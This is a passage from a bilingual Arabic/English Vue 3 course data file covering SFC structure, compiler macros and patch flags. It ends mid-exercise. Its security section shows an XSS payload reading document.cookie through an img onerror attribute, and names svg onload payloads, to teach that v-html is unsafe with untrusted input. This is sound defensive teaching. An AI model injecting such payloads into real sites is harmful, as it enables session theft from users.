import type { CourseLesson } from "@/data/course-types";

export const vueUnit1Part1Lessons: CourseLesson[] = [
  {
    slug: "vue-setup-sfc-composition",
    titleAr:
      "إعداد Vue 3 وبنية المكوّن الواحد (SFC) و`<script setup>`",
    titleEn:
      "Vue 3 setup, Single-File Components (SFC), and `<script setup>`",
    summaryAr:
      "إعداد مشروع Vue 3 حديث مع Vite وTypeScript ونقطة الدخول `createApp`، وتشريح بنية المكوّن الواحد (`<script setup lang=\"ts\">` و`<template>` و`<style scoped>`)، ودور وحدات الماكرو الخاصة بالمُصرّف (Compiler Macros)، وكيف يحسّن مُصرّف Vue 3 شجرة DOM الافتراضية باستخدام Patch Flags وStatic Hoisting، مع قاعدة أمنية صارمة ضد استخدام `v-html` مع مدخلات غير موثوقة.",
    summaryEn:
      "Bootstrapping a modern Vue 3 + Vite + TypeScript application via `createApp`, dissecting Single-File Components (`<script setup lang=\"ts\">`, `<template>`, `<style scoped>`), understanding zero-runtime compiler macros, exploring how Vue 3's compiler accelerates the Virtual DOM with patch flags and static hoisting, and enforcing XSS protection by never passing unsanitized user input to `v-html`.",
    duration: "105 دقيقة",
    source: "https://vuejs.org/guide/scaling-up/sfc.html",
    prerequisitesAr: [
      "إلمام جيد بـ HTML الدلالي وCSS الحديثة ومفاهيم DOM الأساسية.",
      "معرفة بـ JavaScript الحديثة (وحدات ES Modules والدوال السهمية) وأساسيات TypeScript.",
    ],
    prerequisitesEn: [
      "Solid familiarity with semantic HTML, modern CSS, and basic DOM concepts.",
      "Working knowledge of modern JavaScript (ES Modules, arrow functions) and TypeScript fundamentals.",
    ],
    objectivesAr: [
      "تهيئة تطبيق Vue 3 مع Vite وTypeScript وفهم دور `createApp` وعملية ربط التطبيق بالـ DOM عبر `mount()`.",
      "بناء مكوّنات Vue بملف واحد (SFC) باستخدام `<script setup lang=\"ts\">` و`<template>` و`<style scoped>` بشكل سليم.",
      "التمييز بين استيرادات وقت التشغيل ووحدات الماكرو الخاصة بالمُصرّف مثل `defineProps` و`defineEmits` و`defineOptions`.",
      "شرح كيف يقلل مُصرّف Vue 3 تكلفة تحديث الواجهة عبر Static Hoisting وPatch Flags مقارنةً بمقارنة Virtual DOM التقليدية.",
      "تطبيق قواعد أمان القوالب وتجنب ثغرات XSS المرتبطة بتوجيه `v-html`.",
    ],
    objectivesEn: [
      "Bootstrap a Vue 3 + Vite + TypeScript app and trace how `createApp` mounts the root component onto the DOM.",
      "Author clean Single-File Components (SFCs) combining `<script setup lang=\"ts\">`, `<template>`, and `<style scoped>`.",
      "Distinguish runtime imports from build-time compiler macros such as `defineProps`, `defineEmits`, and `defineOptions`.",
      "Explain how Vue 3's compiler-informed Virtual DOM uses static hoisting and patch flags to minimize diffing work.",
      "Apply template security principles and prevent XSS vulnerabilities caused by unsafe `v-html` usage.",
    ],
    explanationAr: [
      "يُعدّ **Vue 3** إطار عمل تقدّميًا (Progressive Framework) لبناء واجهات المستخدم التصريحية؛ يجمع بين بساطة القوالب المستندة إلى HTML وقوة **Composition API** المكتوبة بـ TypeScript. عند بدء مشروع جديد في بيئة إنتاجية حديثة، تعتمد منظومة Vue الرسمية على **Vite** عبر الأداة `create-vue` التي تولّد بنية منظّمة تدعم التحديث اللحظي (HMR) وفحص الأنواع عبر `vue-tsc` دون تعقيد إعدادات التجميع اليدوي.",
      "ينطلق كل تطبيق Vue 3 من استدعاء الدالة `createApp(App)` التي تُنشئ نسخة تطبيق معزولة (Application Instance) يمكن تسجيل المكوّنات العامة والإضافات (Plugins) عليها دون تلويث الحالة العامة لنسخ أخرى في الصفحة نفسها. بعد ذلك، تُستدعى `app.mount('#app')` لربط المكوّن الجذري بعنصر حاوٍ في ملف `index.html` وتحويل شجرة المكوّنات إلى عقد DOM فعلية.",
      "يعتمد التطوير القياسي في Vue 3 على **ملف المكوّن الواحد (Single-File Component — SFC)** بامتداد `.vue`، حيث يجمع في مكان واحد منطق TypeScript داخل `<script setup lang=\"ts\">` وهيكل الواجهة داخل `<template>` والتنسيقات المعزولة داخل `<style scoped>`. هذا التجميع يحقق مبدأ «التماسك الوظيفي» (Separation of Concerns by feature) بدل تفريق ملفات HTML وCSS وJS لنفس الميزة في مجلدات متباعدة.",
      "على مستوى الأداء، يختلف Vue 3 عن الأطر التي تقارن كامل شجرة DOM الافتراضية في كل تحديث؛ إذ يحلّل مُصرّف القوالب ملف `.vue` وقت البناء ليفرّق بين الأجزاء الثابتة والديناميكية. يرفع المُصرّف العقد الثابتة خارج دالة التصيير (**Static Hoisting**) ويُرفق بالعقد الديناميكية أعلامًا بتّية (**Patch Flags**) تخبر وقت التشغيل بأن يفحص النص أو الصنف المتغيّر فقط، مع الحفاظ على التهريب التلقائي للنصوص ضد هجمات حقن الشيفرة (XSS).",
    ],
    explanationEn: [
      "**Vue 3** is a progressive framework for building declarative user interfaces that pairs HTML-based templates with the ergonomic, type-safe **Composition API**. Modern production projects are scaffolded with `create-vue` on top of **Vite**, providing near-instant Hot Module Replacement (HMR), native ES module dev serving, and static template type checking via `vue-tsc`.",
      "Every Vue 3 application begins by calling `createApp(App)`, which returns an isolated application instance. Plugins, global components, and error handlers attach strictly to that instance rather than mutating global state, allowing multiple independent Vue roots on the same page. Calling `app.mount('#app')` renders the root component inside the target DOM container.",
      "Standard Vue development centers on **Single-File Components (SFCs)** saved with the `.vue` extension. Each SFC colocates TypeScript logic in `<script setup lang=\"ts\">`, declarative markup in `<template>`, and encapsulated CSS in `<style scoped>`. Rather than artificially splitting HTML, CSS, and JS across distant folders, SFCs group tightly coupled UI concerns into a cohesive, maintainable unit.",
      "Under the hood, Vue 3 uses a **compiler-informed Virtual DOM**. Because templates follow a constrained, statically analyzable syntax, Vue's compiler hoists static subtrees out of the render function (**Static Hoisting**) and tags dynamic nodes with bitmask **Patch Flags** (`TEXT`, `CLASS`, `PROPS`). At runtime, Vue skips unchanged subtrees and patches only the exact dynamic bindings—while automatically HTML-escaping interpolations to prevent XSS.",
    ],
    sections: [
        {
          "title": {
            "ar": "من الصفر بلا خلفية 1: ما Vue؟",
            "en": "From zero, no background 1: what is Vue?"
          },
          "paragraphs": {
            "ar": [
              "إطار لطيف لبناء واجهات ويب تفاعلية بمكوّنات تجمع الشكل والمنطق في ملف واحد.",
              "هذا الكورس مصمم لمن يبدأ من الصفر بلا أي خلفية سابقة: كل مصطلح جديد يُشرح بلغة بسيطة عند أول ظهوره مع اسمه الإنجليزي، وكل خطوة تُنفّذ أمامك قبل الانتقال لما بعدها. إذا شعرت أن مصطلحًا مرّ دون شرح فهذا خلل نصلحه، لا نقص فيك."
            ],
            "en": [
              "This course starts from zero with no prior background: every new term is explained simply at first use, and each step is done in front of you before moving on."
            ]
          }
        },
        {
          "title": {
            "ar": "من الصفر بلا خلفية 2: تجهيز أدوات Vue خطوة بخطوة",
            "en": "From zero 2: set up Vue tools step by step"
          },
          "paragraphs": {
            "ar": [
              "ثبّت Node.js ثم أنشئ مشروعًا بـ npm create vue@latest واتبع الأسئلة، ثم npm install وnpm run dev. ثبّت VS Code مع إضافة Vue Official.",
              "المحرر (Editor) برنامج كتابة الكود وأشهره VS Code من code.visualstudio.com: يلوّن وينبّه ويكمل. الطرفية (Terminal) نافذة كتابة الأوامر النصية. أنشئ مجلدًا خاصًا بتمارين هذا الكورس وافتحه في المحرر من أول يوم."
            ],
            "en": [
              "VS Code is the usual editor; the terminal is where you type commands. Create a folder for this course's exercises and open it in the editor from day one."
            ]
          }
        },
        {
          "title": {
            "ar": "من الصفر بلا خلفية 3: أول نجاح عملي في Vue",
            "en": "From zero 3: your first practical success in Vue"
          },
          "paragraphs": {
            "ar": [
              "غيّر نص العنوان في src/App.vue إلى Hello, World! واحفظ وشاهد النتيجة فورًا.",
              "لا تنتقل للدرس التالي قبل تنفيذ هذه الخطوة بنفسك ورؤية النتيجة بعينك؛ النجاح الصغير الأول هو وقود الاستمرار، والجامعات تبدأ به دائمًا قبل النظريات."
            ],
            "en": [
              "Do this step yourself and see the result before moving on; the first small success fuels everything after."
            ]
          }
        },
        {
          "title": {
            "ar": "من الصفر بلا خلفية 4: خريطة الترتيب حتى المتقدم",
            "en": "From zero 4: the order through to advanced"
          },
          "paragraphs": {
            "ar": [
              "الترتيب المنطقي الذي يتبعه هذا الكورس: HTML/CSS/JavaScript ثم مكوّنات Vue والبيانات التفاعلية ثم الشروط والحلقات في القوالب ثم إدارة الحالة ومعالجة الأخطاء ثم المتقدم. وستجد هياكل البيانات (Data Structures: طرق تنظيم البيانات) ومعالجة الأخطاء (Error Handling: التعامل الآمن مع ما يفشل) في موضعهما الطبيعي قبل الموضوعات المتقدمة، لأن المتقدم يُبنى على الأساسي لا قبله."
            ],
            "en": [
              "The course follows a logical order from basics through data structures and error handling to advanced topics, because advanced builds on basics."
            ]
          }
        },
      {
        title: {
          ar: "ابدأ من هنا: مثال سهل أولًا قبل أي تفصيل متقدم",
          en: "Start here: an easy example first, before any advanced detail",
        },
        paragraphs: {
          ar: ["قبل شرح كيفية تتبّع Vue للتغييرات من الداخل، انظر إلى أصغر مثال يعمل: رسالة مخزّنة في متغير، وتظهر داخل الصفحة. إذا غيّرت الرسالة، تتغير الصفحة وحدها — وهذه هي فكرة Vue كلها ببساطة."],
          en: ["Before how Vue tracks changes internally, look at the smallest working example: a message stored in a variable and shown on the page. Change the message and the page updates by itself — that is the whole idea of Vue, simply put."],
        },
        code: {
          language: "vue",
          snippet: "<script setup>\nconst message = \"مرحبًا بك في سند\";\n</script>\n\n<template>\n  <h1>{{ message }}</h1>\n</template>",
          explanation: {
            ar: "شرح سطرًا سطرًا: (1) `<script setup>` يفتح جزء JavaScript في الملف. (2) `const message = \"مرحبًا بك في سند\";` يخزّن الرسالة في متغير اسمه message. (3) `</script>` يغلق جزء JavaScript. (4) سطر فارغ للفصل والقراءة فقط. (5) `<template>` يفتح جزء الشكل الذي يراه المستخدم. (6) `<h1>{{ message }}</h1>` يعرض عنوانًا، والقوسان المزدوجان {{ }} يعنيان: ضع هنا قيمة المتغير message. (7) `</template>` يغلق جزء الشكل.",
            en: "Line by line: (1) `<script setup>` opens the JavaScript part of the file. (2) `const message = \"...\";` stores the message in a variable. (3) `</script>` closes the JavaScript part. (4) A blank line, only for readability. (5) `<template>` opens the part the user sees. (6) `<h1>{{ message }}</h1>` shows a heading; double braces mean 'put the value of message here'. (7) `</template>` closes the visible part.",
          },
          expectedOutput: "يظهر على الشاشة عنوان رئيسي: مرحبًا بك في سند",
        },
      },
      {
        "title": {
          "ar": "ابدأ عمليًا أولًا: أنشئ مشروع Vue وعدّادك الأول",
          "en": "Start hands-on: create a Vue project and your first counter"
        },
        "paragraphs": {
          "ar": [
            "أنشئ مشروعك بالأداة الرسمية create-vue كما في الأوامر أدناه (اختر TypeScript عند السؤال)، ثم شغّل خادم التطوير وافتح العنوان المطبوع. بعدها استبدل محتوى src/App.vue بالعدّاد الصغير في التعليق واحفظ.",
            "لاحظ الفكرة الجوهرية فورًا: الرقم متغير تفاعلي (ref)، والزر يغيّره، والواجهة تتحدث وحدها دون أن تلمس DOM بنفسك. هذه هي التفاعلية (Reactivity) التي يشرحها الدرس من الداخل بعد أن رأيتها تعمل بيدك."
          ],
          "en": [
            "Scaffold your project with the official create-vue tool as below (choose TypeScript when asked), start the dev server, and open the printed address. Then replace src/App.vue with the small counter in the comment and save.",
            "Notice the core idea immediately: the number is a reactive variable (ref), the button changes it, and the UI updates by itself without you touching the DOM. That is the reactivity this lesson explains from the inside, after you have seen it work in your hands."
          ]
        },
        "code": {
          "language": "bash",
          "snippet": "# إنشاء مشروع Vue رسمي وتشغيله\nnpm create vue@latest sanad-vue\ncd sanad-vue\nnpm install\nnpm run dev\n# افتح العنوان المطبوع (غالبًا http://localhost:5173)\n# ثم ضع في src/App.vue:\n#   <script setup lang=\"ts\">\n#   import { ref } from 'vue'\n#   const count = ref(0) // عدّاد تفاعلي\n#   </script>\n#   <template>\n#     <button @click=\"count++\">ضغطات: {{ count }}</button>\n#   </template>",
          "explanation": {
            "ar": "إنشاء رسمي ثم تشغيل؛ والعدّاد في التعليق يريك التفاعلية كاملة في خمسة أسطر: حالة، وحدث، وعرض يتحدث وحده.",
            "en": "Official scaffolding, then run; the counter in the comment shows reactivity whole in five lines: state, event, and a view that updates itself."
          },
          "expectedOutput": "VITE ready in 300 ms\n➜  Local:   http://localhost:5173/\n(ثم يظهر زر: ضغطات: 0، ويزيد مع كل ضغطة)"
        },
        "callout": {
          "kind": "tip",
          "title": {
            "ar": "نصيحة: أول نجاح قبل الخريطة",
            "en": "Tip: first success before the map"
          },
          "body": {
            "ar": "اضغط الزر عشر مرات وغيّر الرقم الابتدائي؛ إحساسك بأن الواجهة تتبع الحالة هو أساس كل دروس Vue القادمة.",
            "en": "Click the button ten times and change the starting number; feeling the UI follow the state is the foundation of every Vue lesson ahead."
          }
        }
      },
      {
        title: {
          ar: "تهيئة المشروع مع Vite ونقطة الدخول `createApp`",
          en: "Bootstrapping with Vite and the `createApp` entry point",
        },
        paragraphs: {
          ar: [
            "الأداة الرسمية لإنشاء مشاريع Vue 3 هي `create-vue` المبنية على Vite. تتيح لك تفعيل TypeScript وVue Router وPinia وESLint وVitest أثناء التوليد، وتُنتج ملف دخول رئيسي `src/main.ts` يستدعي `createApp` لإنشاء التطبيق وربطه بالعنصر `#app` داخل `index.html`.",
            "يمتلك كائن التطبيق المُعاد من `createApp` خصائص إعداد مهمة مثل `app.config.errorHandler` لالتقاط الأخطاء غير المعالجة في المكوّنات مركزيًا، وكذلك `app.use()` لتسجيل الإضافات، وذلك قبل استدعاء `app.mount('#app')` كخطوة أخيرة.",
          ],
          en: [
            "The official project scaffolder for Vue 3 is `create-vue`, powered by Vite. It configures TypeScript, `vue-tsc`, Vite's `@vitejs/plugin-vue`, and optional tooling like Router or Pinia out of the box, generating `src/main.ts` as the application bootstrap entry.",
            "The application instance returned by `createApp` exposes instance-scoped configuration such as `app.config.errorHandler` for centralized error reporting and `app.use()` for registering plugins. Always finish configuring the instance before calling `app.mount('#app')`.",
          ],
        },
        code: {
          language: "typescript",
          snippet: `// src/main.ts
import { createApp } from "vue";
import App from "./App.vue";

const app = createApp(App);

app.config.errorHandler = (err, _instance, info) => {
  // سجّل بيانات تشخيص مهيكلة دون كشف أسرار مستخدم حساسة
  console.error("[Vue App Error]", { info, message: err instanceof Error ? err.message : String(err) });
};

app.mount("#app");`,
          explanation: {
            ar: "ينشئ `createApp(App)` نسخة تطبيق معزولة، ويضبط معالج أخطاء مركزي قبل ربط المكوّن الجذري بالعنصر `#app`.",
            en: "`createApp(App)` constructs an isolated app instance and registers a centralized error handler before mounting the root component to `#app`.",
          },
          expectedOutput:
            "Mounts <App /> into <div id=\"app\"> in index.html and forwards uncaught component errors to the configured handler.",
        },
      },
      {
        title: {
          ar: "تشريح المكوّن الواحد (`SFC`) و`<script setup lang=\"ts\">`",
          en: "Anatomy of a Single-File Component (`SFC`) and `<script setup lang=\"ts\">`",
        },
        paragraphs: {
          ar: [
            "يتكوّن ملف `.vue` عادةً من ثلاث كتل: `<script setup lang=\"ts\">` لتعريف الحالة والدوال والخصائص، و`<template>` لوصف بنية الواجهة تصريحيًا، و`<style scoped>` لكتابة أنماط محصورة بهذا المكوّن فقط.",
            "يُعدّ `<script setup>` اختصارًا يُصرَّف وقت البناء لـ Composition API: كل متغيّر أو دالة أو مكوّن مستورد على المستوى الأعلى يصبح متاحًا مباشرةً في `<template>` دون الحاجة لكتابة دالة `setup()` وإعادة كائن ضخم من المتغيّرات. أما السمة `scoped` في `<style scoped>` فتجعل مُصرّف Vue يضيف سمة بيانات فريدة مثل `data-v-7ba5bd90` إلى عناصر المكوّن ومحددات CSS الخاصة به لمنع تسرب الأنماط إلى بقية الصفحة.",
          ],
          en: [
            "A `.vue` file typically organizes three blocks: `<script setup lang=\"ts\">` for typed reactive logic, `<template>` for declarative HTML-based markup, and `<style scoped>` for component-encapsulated CSS.",
            "`<script setup>` is compile-time syntactic sugar for the Composition API: every top-level binding, function, and imported component is automatically exposed to `<template>` with zero boilerplate `return {}` object. Adding `scoped` to `<style>` instructs the SFC compiler to stamp a unique hash attribute (e.g., `data-v-7ba5bd90`) onto the component's elements and rewrite CSS selectors so styles never leak globally.",
          ],
        },
        code: {
          language: "vue",
          snippet: `<script setup lang="ts">
import { ref } from "vue";

interface CourseBadgeProps {
  title: string;
  lessonsCount: number;
}

const props = defineProps<CourseBadgeProps>();
const enrolled = ref(false);

function toggleEnrollment(): void {
  enrolled.value = !enrolled.value;
}
</script>

<template>
  <article class="course-badge">
    <h2 class="course-title">{{ props.title }}</h2>
    <p class="course-meta">{{ props.lessonsCount }} lessons</p>
    <button type="button" class="action-btn" @click="toggleEnrollment">
      {{ enrolled ? "Enrolled" : "Enroll Now" }}
    </button>
  </article>
</template>

<style scoped>
.course-badge {
  border: 1px solid #cbd5e1;
  border-radius: 0.75rem;
  padding: 1rem;
}

.action-btn {
  margin-top: 0.5rem;
  cursor: pointer;
}
</style>`,
          explanation: {
            ar: "تُتاح المتغيّرات `props` و`enrolled` والدالة `toggleEnrollment` مباشرةً في `<template>`، بينما تُعزل الأصناف `.course-badge` و`.action-btn` تلقائيًا عبر سمة `data-v-*`.",
            en: "Top-level bindings (`props`, `enrolled`, `toggleEnrollment`) are directly accessible in `<template>`, while `.course-badge` and `.action-btn` are isolated via generated `data-v-*` attributes.",
          },
          expectedOutput:
            "Renders a scoped card displaying the course title, lesson count, and a button that toggles between \"Enroll Now\" and \"Enrolled\".",
        },
      },
      {
        title: {
          ar: "وحدات الماكرو الخاصة بالمُصرّف (Compiler Macros) في Vue 3.5",
          en: "Compiler macros in Vue 3.5 `<script setup>`",
        },
        paragraphs: {
          ar: [
            "عند استخدام `<script setup>`، توفّر Vue مجموعة من **وحدات الماكرو الخاصة بالمُصرّف** مثل `defineProps` و`defineEmits` و`defineModel` و`defineExpose` و`defineOptions`. لا تحتاج هذه الدوال إلى استيرادها من حزمة `vue` لأنها ليست دوال وقت تشغيل عادية، بل توجيهات يعالجها مُصرّف SFC أثناء البناء ويحوّلها إلى تعريفات مكوّن قياسية مع تحقق كامل من أنواع TypeScript.",
            "بدءًا من **Vue 3.5**، أصبحت ميزة **Reactive Props Destructure** مستقرة ومفعّلة افتراضيًا؛ ما يسمح بتفكيك `defineProps` مباشرةً مع قيم افتراضية قياسية لـ JavaScript (مثل `const { title = 'Vue 3', compact = false } = defineProps<Props>()`) مع بقاء الخصائص تفاعلية تلقائيًا عند تمريرها إلى `computed` أو القالب.",
          ],
          en: [
            "Inside `<script setup>`, Vue provides **compiler macros**—including `defineProps`, `defineEmits`, `defineModel`, `defineExpose`, and `defineOptions`. You do not import them from `vue` because they are erased and transformed by the SFC compiler at build time into standard component options with full TypeScript inference.",
            "Starting in **Vue 3.5**, **Reactive Props Destructure** is stable by default: you can destructure `defineProps<Props>()` with native JavaScript default values (e.g., `const { title = 'Vue 3', compact = false } = defineProps<Props>()`) while the compiler automatically preserves reactivity by rewriting references to `props.title`.",
          ],
        },
        code: {
          language: "vue",
          snippet: `<script setup lang="ts">
// وحدات مترجم لا تتطلب استيرادًا من "vue"
defineOptions({
  name: "LessonHeader",
  inheritAttrs: false,
});

interface Props {
  title: string;
  level?: "beginner" | "intermediate" | "advanced";
}

// تفكيك خصائص تفاعلي Vue 3.5+ بقيم افتراضية أصلية
const { title, level = "beginner" } = defineProps<Props>();

const emit = defineEmits<{
  bookmark: [lessonTitle: string];
}>();

function handleBookmark(): void {
  emit("bookmark", title);
}
</script>

<template>
  <header class="lesson-header">
    <h1>{{ title }}</h1>
    <span class="badge">{{ level }}</span>
    <button type="button" @click="handleBookmark">Bookmark</button>
  </header>
</template>`,
          explanation: {
            ar: "يحوّل مُصرّف Vue 3.5 تفكيك `defineProps` إلى وصول تفاعلي عبر كائن الخصائص، ويولّد تحققات الأنواع لأحداث `defineEmits` دون أي تكلفة استيراد إضافية.",
            en: "The Vue 3.5 compiler rewrites destructured prop reads to stay reactive and enforces strongly typed event payloads for `defineEmits` at compile time.",
          },
          expectedOutput:
            "Renders a header with the reactive title, default level \"beginner\" when omitted, and emits a typed \"bookmark\" event on click.",
        },
        table: {
          title: {
            ar: "وحدات الماكرو الأساسية في `<script setup>` ومهامها",
            en: "Core `<script setup>` compiler macros and their responsibilities",
          },
          headers: {
            ar: ["الماكرو", "الوظيفة", "ملاحظة مهمّة في Vue 3.5+"],
            en: ["Macro", "Purpose", "Key Vue 3.5+ note"],
          },
          rows: [
            {
              cellsAr: [
                "`defineProps<T>()`",
                "تعريف الخصائص الواردة من المكوّن الأب بأنواع TypeScript",
                "يدعم التفكيك التفاعلي مع قيم افتراضية أصلية في JS",
              ],
              cellsEn: [
                "`defineProps<T>()`",
                "Declares typed incoming props from the parent component",
                "Supports Reactive Props Destructure with native JS defaults",
              ],
            },
            {
              cellsAr: [
                "`defineEmits<T>()`",
                "تعريف الأحداث المخصّصة وحمولاتها المُرسلة للأب",
                "يدعم صيغة الـ tuple المختصرة `event: [arg: Type]`",
              ],
              cellsEn: [
                "`defineEmits<T>()`",
                "Declares custom events and typed payloads emitted upward",
                "Supports concise named tuple syntax `event: [arg: Type]`",
              ],
            },
            {
              cellsAr: [
                "`defineModel<T>()`",
                "إنشاء ربط ثنائي الاتجاه `v-model` مع الأب تلقائيًا",
                "يغني عن كتابة `modelValue` و`update:modelValue` يدويًا",
              ],
              cellsEn: [
                "`defineModel<T>()`",
                "Declares a two-way `v-model` binding ref automatically",
                "Eliminates boilerplate `modelValue` + `update:modelValue`",
              ],
            },
            {
              cellsAr: [
                "`defineExpose()`",
                "تحديد الدوال أو القيم المكشوفة عبر Template Ref للأب",
                "المكوّنات بـ `<script setup>` مغلقة افتراضيًا لتعزيز التغليف",
              ],
              cellsEn: [
                "`defineExpose()`",
                "Explicitly exposes methods/state to parent template refs",
                "`<script setup>` components are closed by default for encapsulation",
              ],
            },
            {
              cellsAr: [
                "`defineOptions()`",
                "ضبط خيارات المكوّن مثل `name` و`inheritAttrs`",
                "يغني عن إضافة كتلة `<script>` ثانية في نفس الملف",
              ],
              cellsEn: [
                "`defineOptions()`",
                "Sets component options like `name` and `inheritAttrs`",
                "Avoids needing a second `<script>` block in the same SFC",
              ],
            },
          ],
        },
      },
      {
        title: {
          ar: "شجرة DOM الافتراضية المحسّنة بالمُصرّف (Patch Flags) وأمان القوالب",
          en: "Compiler-informed Virtual DOM (Patch Flags) and template security",
        },
        paragraphs: {
          ar: [
            "يُنتج مُصرّف Vue 3 من كتلة `<template>` دالة تصيير تُنشئ عقدًا افتراضية (VNodes) لكنها مشفّرة بتلميحات ذكية: العقد الثابتة بالكامل تُرفع خارج الدالة (**Static Hoisting**) لتُنشأ مرة واحدة فقط، بينما تحمل العقد المتغيّرة رقمًا ثنائيًا يُسمّى **Patch Flag** مثل `1 /* TEXT */` أو `2 /* CLASS */`. عند تحديث الحالة، يقفز وقت التشغيل مباشرةً إلى العقد الديناميكية المسجّلة في Block Tree ويحدّث الجزء المحدّد فقط.",
            "بالتوازي مع الأداء، يوفّر قالب Vue حماية مدمجة ضد **البرمجة العابرة للمواقع (XSS)**؛ إذ يحوّل التعبير `{{ userInput }}` جميع المحارف الخاصة مثل `<` و`>` إلى كيانات HTML نصية آمنة. في المقابل، يتجاوز التوجيه **`v-html`** هذا التهريب ويدرج النص كـ `innerHTML` خام، مما يعني أن تمرير أي نص مصدره المستخدم أو واجهة API غير موثوقة إلى `v-html` يفتح ثغرة XSS فورية تسمح بتنفيذ JavaScript خبيث وسرقة الجلسات.",
          ],
          en: [
            "Vue 3 compiles `<template>` into an optimized render function producing VNodes annotated with compile-time hints. Completely static elements are lifted outside the render function (**Static Hoisting**) so they are allocated once and reused, while dynamic elements receive a bitmask **Patch Flag** (such as `1 /* TEXT */` or `2 /* CLASS */`). On state updates, the runtime walks only the flat dynamic array inside the Block Tree and patches the exact flagged property.",
            "Alongside performance, Vue templates enforce built-in **XSS defense**: mustache interpolation `{{ userInput }}` automatically escapes HTML metacharacters (`<`, `>`, `&`, `\"`, `'`) as plain text. By contrast, **`v-html`** bypasses escaping and writes raw `innerHTML`. Passing untrusted user input or unvalidated API content to `v-html` creates an immediate XSS vulnerability capable of executing arbitrary scripts in the user's browser.",
          ],
        },
        code: {
          language: "vue",
          snippet: `<script setup lang="ts">
import { ref } from "vue";

// افترض أن هذه السلسلة جاءت من نموذج تعليق غير موثوق
const untrustedComment = ref('<img src="x" onerror="alert(document.cookie)">Hello!');
</script>

<template>
  <!-- عنوان ثابت: يرفعه مترجم Vue مرة -->
  <section class="comment-box">
    <h3>Student Comment</h3>

    <!-- آمن: استيفاء الشاربين يهرب وسوم HTML تلقائيًا لنص عادي -->
    <p class="safe-text">{{ untrustedComment }}</p>

    <!-- لا تفعل هذا أبدًا بمدخل غير موثوق:
    <p v-html="untrustedComment"></p>
    -->
  </section>
</template>`,
          explanation: {
            ar: "العنوان `<h3>` يُرفع كعقدة ثابتة، بينما تحصل الفقرة `<p>` على Patch Flag من نوع `TEXT` وتعرض النص الخبيث كنص عادي غير قابل للتنفيذ بدل حقنه في DOM.",
            en: "The static `<h3>` is hoisted once, while `<p>` receives a `TEXT` patch flag and safely renders the malicious payload as literal escaped text rather than executable DOM.",
          },
          expectedOutput:
            "Displays the literal string '<img src=\"x\" onerror=\"alert(document.cookie)\">Hello!' as harmless plain text with zero script execution.",
        },
        callout: {
          kind: "security",
          title: {
            ar: "تحذير أمني صارم: لا تستخدم `v-html` مطلقًا مع مدخلات غير موثوقة",
            en: "Security rule: never render unsanitized user input with `v-html`",
          },
          body: {
            ar: "يتعامل `v-html` مع السلسلة النصية كـ HTML خام عبر `innerHTML`، مما يسمح بوسوم مثل `<img onerror=...>` أو `<svg onload=...>` بتنفيذ شيفرة خبيثة داخل أصل تطبيقك (Origin). استخدم دائمًا التضمين النصي `{{ }}` كخيار افتراضي. وإذا كان لديك محتوى غني موثّق يتطلب HTML (مثل ناتج محرّر Markdown)، فعقّمه أولًا بمكتبة متخصصة موثوقة مثل **DOMPurify** مع سياسة Content Security Policy (CSP) صارمة.",
            en: "`v-html` injects raw markup via `innerHTML`, letting payloads like `<img onerror=...>` or `<svg onload=...>` execute arbitrary JavaScript within your application's origin. Always default to `{{ }}` text interpolation. If rich HTML output is genuinely required (such as rendered Markdown), sanitize it strictly with a vetted sanitizer like **DOMPurify** and pair it with a restrictive Content Security Policy (CSP).",
          },
        },
      },
    ],
    pitfalls: [
      {
        kind: "warning",
        title: {
          ar: "محاولة استيراد وحدات الماكرو أو استدعائها داخل شرط أو دالة",
          en: "Importing compiler macros or calling them conditionally",
        },
        body: {
          ar: "وحدات الماكرو مثل `defineProps` و`defineEmits` ليست دوال وقت تشغيل؛ يجب استدعاؤها على المستوى الأعلى مباشرةً داخل `<script setup>` دون وضعها داخل `if` أو دالة فرعية، ودون الحاجة لاستيرادها من `vue`.",
          en: "Compiler macros like `defineProps` and `defineEmits` are compile-time transforms, not runtime helpers. Always invoke them at the top level of `<script setup>`—never inside `if` blocks or nested functions—and do not import them from `vue`.",
        },
      },
      {
        kind: "warning",
        title: {
          ar: "نسيان تأثير `<style scoped>` عند استهداف عناصر داخل مكوّن ابن",
          en: "Expecting `<style scoped>` selectors to penetrate child components",
        },
        body: {
          ar: "لا تتطابق محددات CSS داخل `<style scoped>` مع العناصر الداخلية لمكوّن ابن (باستثناء العنصر الجذري الوحيد للابن). لتخصيص مظهر الابن بشكل منضبط، فضّل تمرير خصائص (`props`) أو متغيّرات CSS مخصّصة، ولا تلجأ إلى `:deep()` إلا للضرورة القصوى.",
          en: "Selectors inside `<style scoped>` do not match inner elements of child components (aside from a child's single root element). Prefer passing explicit `props` or CSS custom properties to theme children, reserving `:deep()` only for unavoidable third-party wrapper overrides.",
        },
      },
    ],
    exercises: [
      {
        title: {
          ar: "تمرين 1: بناء بطاقة درس متكاملة بصيغة SFC وTypeScript",
          en: "Exercise 1: Build a typed SFC lesson card with `<script setup>`",
        },
        prompt: {
          ar: "أنشئ مكوّن Vue 3 بصيغة SFC يُدعى `LessonCard.vue` يستقبل خصائص الدرس باستخدام تفكيك `defineProps` التفاعلي في Vue 3.5، ويسمح بتبديل حالة الإكمال محليًا وإرسال حدث `completed` للأب.",
          en: "Create a Vue 3 SFC named `LessonCard.vue` that receives typed lesson props via reactive props destructuring Vue 3.5, toggles completion state locally, and emits a typed `completed` event to its parent.",
        },
        requirements: {
          ar: [
            "استخدم `<script setup lang=\"ts\">` مع واجهة TypeScript للخصائص (`title: string` و`duration?: string` بقيمة افتراضية `'30 min'`).",
            "عرّف حدث `completed` عبر `defineEmits` بحيث يرسل كائنًا `{ title: string; done: boolean }`.",
            "اعرض البيانات بتضمين نصي آمن `{{ }}` فقط دون استخدام `v-html`.",
            "اعزل الأنماط باستخدام `<style scoped>`.",
          ],
          en: [
            "Use `<script setup lang=\"ts\">` with a TypeScript props interface (`title: string`, optional `duration?: string` defaulting to `'30 min'`).",
            "Declare a typed `completed` event via `defineEmits` emitting `{ title: string; done: boolean }`.",
            "Render all text safely using mustache interpolation `{{ }}` without `v-html`.",
            "Encapsulate component styling using `<style scoped>`.",
          ],
        },
        hint: {
          ar: "في Vue 3.5 يمكنك كتابة `const { title, duration = '30 min' } = defineProps<Props>()` مباشرةً ثم إنشاء `const isDone = ref(false)`.",
          en: "In Vue 3.5 you can write `const { title, duration = '30 min' } = defineProps<Props>()` directly, paired with `const isDone = ref(false)`.",
        },
        solution: {
          language: "vue",
          code: `<script setup lang="ts">
import { ref } from "vue";

interface Props {
  title: string;
  duration?: string;
}

const { title, duration = "30 min" } = defineProps<Props>();

const emit = defineEmits<{
  completed: [payload: { title: string; done: boolean }];
